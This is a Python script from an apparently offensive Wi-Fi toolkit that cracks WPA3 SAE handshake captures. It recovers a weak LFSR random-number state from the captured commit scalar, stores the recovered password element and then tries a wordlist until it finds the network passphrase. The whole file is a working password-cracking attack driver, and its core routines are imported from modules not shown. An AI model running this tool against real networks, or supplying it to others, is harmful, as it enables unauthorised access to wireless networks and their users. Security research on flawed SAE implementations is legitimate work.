"""Crack one captures/*_sae.json against a wordlist: search for the LFSR state when the file has
none, store the recovered PWE back into it, then walk the wordlist."""
import argparse
import sys
import time
from pathlib import Path

from wifit3.crack.passwords import read_passwords
from wifit3.crack.sae_recovery import passphrase_matches, sae_target, store_recovered_state
from wifit3.crack.state_search import recover_state, worker_processes
from wifit3.dot11.sae import STATUS_SAE_HASH_TO_ELEMENT
from wifit3.persist.sae_capture import read_sae_capture, write_sae_capture


def _report_search(done: int, total: int) -> None:
    """Redraw only when the whole-number percentage moves, on stderr so a redirect keeps the
    cracked passphrase alone on stdout."""
    percent = done * 100 // total
    if percent != (done - 1) * 100 // total:
        print(f"\r[*] state search {percent}%", end="", file=sys.stderr, flush=True)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("capture", help="a captures/*_sae.json file")
    parser.add_argument("wordlist")
    parser.add_argument("--processes", type=int, default=worker_processes())
    args = parser.parse_args()

    path = Path(args.capture)
    capture = read_sae_capture(path)
    if capture is None:
        sys.exit(f"[-] {path.name} is not a readable SAE capture")
    if capture.status == STATUS_SAE_HASH_TO_ELEMENT:
        algorithm = "hash-to-element"
    else:
        algorithm = "hunting-and-pecking"
    print(f"[*] {capture.ssid} {capture.bssid} status {capture.status} ({algorithm})")

    if capture.mask is None:
        started = time.monotonic()
        state = recover_state(capture.scalar, args.processes, _report_search)
        print(file=sys.stderr)
        if state is None or not store_recovered_state(capture, state):
            sys.exit(f"[-] no LFSR state for this commit "
                     f"after {time.monotonic() - started:.1f} s")
        write_sae_capture(capture, path)
        print(f"[+] state 0x{state:08x} in {time.monotonic() - started:.1f} s, "
              f"PWE stored in {path.name}")
    else:
        print(f"[*] state 0x{capture.lfsr_state:08x} already recovered")

    target = sae_target(capture)
    if target is None:
        sys.exit("[-] the capture has no SSID to build a target from")

    started = time.monotonic()
    tried = 0
    for passphrase in read_passwords(Path(args.wordlist)):
        tried += 1
        if passphrase_matches(target, passphrase.encode()):
            print(f"[+] passphrase: {passphrase}  ({tried} candidates, "
                  f"{time.monotonic() - started:.1f} s)")
            return
    elapsed = time.monotonic() - started
    print(f"[-] not in the wordlist ({tried} candidates, {elapsed:.1f} s, "
          f"{tried / elapsed:.0f}/s)")


if __name__ == "__main__":
    main()
